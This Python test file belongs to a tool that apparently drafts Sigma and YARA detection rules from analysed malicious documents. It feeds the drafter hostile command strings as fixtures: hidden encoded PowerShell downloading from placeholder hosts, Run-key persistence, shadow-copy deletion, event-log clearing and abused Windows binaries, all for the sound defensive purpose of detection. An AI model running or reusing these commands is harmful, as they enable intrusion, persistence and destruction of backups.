"""Drafts of rules from a case (docutracex/ruledraft.py, rulecheck.py). Every name and address is invented."""

from __future__ import annotations

import importlib.util
import sys
import threading
import time
from pathlib import Path

import pytest

from docutracex import appsettings, rulecheck, ruledraft

sys.path.insert(0, str(Path(__file__).parent))
from test_findings_groups_ui import _free_port  # noqa: E402
from test_js_techniques import _analyze  # noqa: E402

SAMPLES = Path(__file__).resolve().parent.parent / "samples"
O = {"author": "ana", "prefix": "CUSTOM", "level": "critical", "date": "2026-01-02"}
SIGMA = pytest.mark.skipif(importlib.util.find_spec("sigma") is None, reason="pySigma not installed")
YARA = pytest.mark.skipif(importlib.util.find_spec("yara") is None, reason="yara-python not installed")


def _launch(command: str, kind: str = "vba", location: str = "", **more: object) -> dict:
    return {"vbscript": {"scripts": [{"kind": kind, "location": location, "resolution": {"steps": [{"what": "WScript.Shell.Run launches", "value": repr(command)}], **more}}]}}


@pytest.mark.parametrize("command, want", [
    (r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop', ("powershell", False)), ('cmd /c start "" %TEMP%\\visor.exe', ("visor", True)), ("cmd.exe /c powershell -w hidden", ("powershell", True)),
    ("cmd.exe /k", ("cmd", False)), ("pwsh -c x", ("powershell", False)), ("", ("", False))])
def test_what_ends_up_running(command: str, want: tuple[str, bool]) -> None:
    program, _c, through = ruledraft.program_of(command)
    assert (program, through) == want


def test_the_rule_says_who_starts_what() -> None:
    [d] = ruledraft.sigma("case", _launch("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A"), "nota.docm", O)
    assert d["title"] == "Word Starts PowerShell (Hidden, Encoded)" and d["case"] is True and d["everyday"] == 0
    for part in ("title: CUSTOM Word Starts PowerShell (Hidden, Encoded)\n", "author: 'ana'\n", "date: 2026-01-02\n", "level: critical\n", r"ParentImage|endswith: '\WINWORD.EXE'", "- attack.t1564.003", "condition: all of selection_*"):
        assert part in d["rule"], d["rule"]
    assert ruledraft.sigma("case", _launch("powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A"), "nota.docm", O)[0]["rule"] == d["rule"]      # the same id every time
    # through cmd, it is cmd what Word starts
    [d] = ruledraft.sigma("case", _launch("cmd /c powershell -w hidden iwr https://visor.example/a"), "tabla.xlsm", O)
    assert d["title"] == "Excel Starts PowerShell Through Cmd (Hidden, Download)" and r"Image|endswith: '\cmd.exe'" in d["rule"] and d["case"] is True


def test_nothing_of_the_case_goes_into_a_rule() -> None:
    command = r'powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A; iwr https://visor-ledger.example/zz9.exe -o C:\Users\marta\AppData\Local\Temp\zz9.exe'
    mods = _launch(command, downloads=[{"url": "https://visor-ledger.example/zz9.exe", "use": "saves it, then runs it", "saved_to": r"C:\Users\marta\AppData\Local\Temp\zz9.exe"}])
    mods["vbscript"]["scripts"][0]["resolution"]["steps"] += [{"what": "x launches", "value": repr(r"C:\Users\marta\AppData\Local\Temp\zz9.exe")}, {"what": "WScript.Shell.RegWrite", "value": r"HKCU\\Software\\CurrentVersion\\Run\\Zz9"}]
    drafts = ruledraft.sigma("case", mods, "factura-marta.docm", O)
    assert {d["title"] for d in drafts} == {"Word Starts PowerShell (Hidden, Encoded, Download)", "Word Starts a Program from a User Folder", "Word Writes a Program or Script in a User Folder", "Word Writes a Run Key"}
    everything = "".join(d["rule"] + d["title"] for d in drafts).lower()
    assert not any(x in everything for x in ("ledger", "zz9", "marta", "factura", "sqbf", ".example"))


def test_ordinary_things_make_no_rule() -> None:
    for command in ("powershell -File build.ps1", "certutil -hashfile acta.pdf SHA256", "notepad acta.txt", "schtasks /query"):
        assert not ruledraft.sigma("case", _launch(command), "nota.docm", O), command
    assert not ruledraft.sigma("case", _launch("powershell -w hidden -File a.ps1", "batch"), "a.bat", O)            # one switch, from anywhere
    page = {"javascript": {"scripts": [{"kind": "jscript/js", "location": "file:visor.html", "resolution": {"downloads": [{"url": "https://visor.example/a", "use": "navigates"}]}}]}}
    assert not ruledraft.sigma("case", page, "visor.html", O)                                                       # the browser, not Script Host


def test_the_author_and_the_settings_cannot_break_a_rule(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    o = ruledraft.options("ana'\n\"x: y", {"prefix": "A-B", "level": "low"})
    [d] = ruledraft.sigma("case", _launch("mshta https://visor.example/a"), "nota.docm", o)
    assert "author: 'ana'' \"x: y'\n" in d["rule"] and ruledraft._quoted(o["author"]) == "ana' x: y"
    monkeypatch.setattr(appsettings, "config_dir", lambda: tmp_path)
    monkeypatch.setattr(appsettings, "settings_path", lambda: tmp_path / "settings.json")
    assert appsettings.rule_settings() == {"prefix": "", "level": "high"}
    assert appsettings.set_rule_settings(" CUSTOM ", "critical") == {"prefix": "CUSTOM", "level": "critical"} == appsettings.rule_settings()
    for bad in (("a: b", "high"), ("x" * 41, "high"), ("", "urgent")):
        with pytest.raises(ValueError):
            appsettings.set_rule_settings(*bad)


@SIGMA
def test_every_draft_the_tables_can_make_converts(tmp_path: Path) -> None:
    """One command for each switch of the table, from each host."""
    commands = {"powershell": "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A iwr iex Add-MpPreference FromBase64String", "certutil": "certutil -urlcache -decode", "bitsadmin": "bitsadmin /transfer", "curl": "curl -o a", "mshta": "mshta http://a",
                "rundll32": r"rundll32 %TEMP%\a javascript:", "regsvr32": r"regsvr32 /i:http scrobj %TEMP%\a", "msiexec": "msiexec /i https://a", "schtasks": "schtasks /create", "reg": r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                "vssadmin": "vssadmin delete shadows", "wmic": "wmic shadowcopy delete", "wbadmin": "wbadmin delete catalog", "bcdedit": "bcdedit recoveryenabled no", "wevtutil": "wevtutil cl System", "net": "net user a /add",
                "cmstp": "cmstp /s a", "wscript": r"wscript %TEMP%\a.vbs"}
    assert set(commands) == set(ruledraft._PROGRAMS)
    drafts = []
    for program, command in commands.items():
        for c in (command, f"cmd /c {command}"):
            [d] = ruledraft.sigma("case", _launch(c), "nota.docm", O)
            assert d["case"] is True and d["everyday"] == 0, (program, d["rule"])
            drafts.append(d)
    drafts += ruledraft.sigma("case", {}, "a.html", O, frozenset({"html_clickfix"}))
    code = "$w=New-Object Net.WebClient; [Reflection.Assembly]::Load([Convert]::FromBase64String($w.DownloadString('https://visor.example/a')))"
    drafts += ruledraft.sigma("case", {"powershell": {"scripts": [{"kind": "powershell", "code": code}]}}, "a.ps1", O)
    got = rulecheck.run(drafts, tmp_path)["results"]
    assert len(got) == len(drafts) == 2 * len(commands) + 2 and all(r.get("cql") for r in got), [r for r in got if not r.get("cql")]


@YARA
def test_a_yara_draft_is_tried(tmp_path: Path) -> None:
    good = {"kind": "yara", "rule": 'rule a { strings: $a = "innerHTML" condition: $a }', "file": str(Path(ruledraft.__file__).parent / "web" / "static" / "app.js"), "ext": [".js"]}
    a, b = rulecheck.run([good, {**good, "rule": "rule b {"}], tmp_path)["results"]
    assert a["matches"] is True and a["clean"] > 0 and a["clean_hits"] > 0 and a["clean_names"] and "compile" in b["error"]


@pytest.fixture
def client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path)
    return TestClient(create_app())


@YARA
def test_the_samples(client) -> None:
    cid, _ = _analyze(client, "sample.eml", (SAMPLES / "email" / "sample.eml").read_bytes())
    d = client.post(f"/api/cases/{cid}/ruledrafts").json()
    assert not d["problem"] and {x["kind"] for x in d["drafts"]} == {"sigma", "yara"}
    for x in d["drafts"]:
        assert x.get("matches", True) and not x.get("error") and not x["everyday"] if x["kind"] == "sigma" else x["matches"] and not x["clean_hits"], x
    iocs = client.get(f"/api/cases/{cid}/components").json()["iocs"]["iocs"]
    text = str([x["rule"] for x in d["drafts"]]).lower()
    assert not [i["value"] for i in iocs if i["type"] in ("url", "domain", "ipv4", "email") and i["value"].lower() in text]
    cid, _ = _analyze(client, "sample_clickfix_page.html", (SAMPLES / "html" / "sample_clickfix_page.html").read_bytes())
    titles = [x["title"] for x in client.post(f"/api/cases/{cid}/ruledrafts").json()["drafts"]]
    assert titles == ["Command Pasted in the Run Dialog", "HTML Page (Tells the Reader to Open Run, Fills the Clipboard)"]
    cid, _ = _analyze(client, "sample_pdf_invoice_clean.pdf", (SAMPLES / "pdf" / "sample_pdf_invoice_clean.pdf").read_bytes())
    assert client.post(f"/api/cases/{cid}/ruledrafts").json()["drafts"] == []


@pytest.mark.skipif(importlib.util.find_spec("playwright") is None, reason="playwright not installed")
@SIGMA
@YARA
def test_on_the_page(client) -> None:
    import uvicorn
    cid, _ = _analyze(client, "sample.eml", (SAMPLES / "email" / "sample.eml").read_bytes())
    port = _free_port()
    server = uvicorn.Server(uvicorn.Config(client.app, host="127.0.0.1", port=port, log_level="warning"))
    threading.Thread(target=server.run, daemon=True).start()
    while not server.started:
        time.sleep(0.05)
    try:
        from playwright.sync_api import sync_playwright
        with sync_playwright() as pw:
            try:
                browser = pw.chromium.launch()
            except Exception as exc:  # noqa: BLE001
                pytest.skip(f"chromium not available: {exc}")
            page = browser.new_context(permissions=["clipboard-read", "clipboard-write"]).new_page()
            errors: list[str] = []
            page.on("pageerror", lambda e: errors.append(str(e)))
            page.goto(f"http://127.0.0.1:{port}/")
            page.evaluate("(id) => openComponents(id, 'findings')", cid)
            page.wait_for_selector("[data-case-verdict]")
            page.click('.tab[data-view="reports"]')
            page.click('[data-rtab="rules"]')
            assert page.locator(".draft").count() == 0                       # nothing until it is asked for
            page.click("[data-drafts-make]")
            page.locator(".draft").first.wait_for(timeout=60000)
            page.click('[data-draft="0"] [data-draft-show="cql"]')
            assert "ProcessRollup2" in page.inner_text('[data-draft="0"] .draft-text')
            page.click('[data-draft="0"] [data-draft-copy]')
            page.get_by_text("Copied ✓").wait_for()
            assert "ProcessRollup2" in page.evaluate("navigator.clipboard.readText()")
            with page.expect_download() as got:
                page.locator('.draft [data-draft-save]').last.click()
            assert got.value.suggested_filename.endswith(".yar")
            assert not errors
            browser.close()
    finally:
        server.should_exit = True
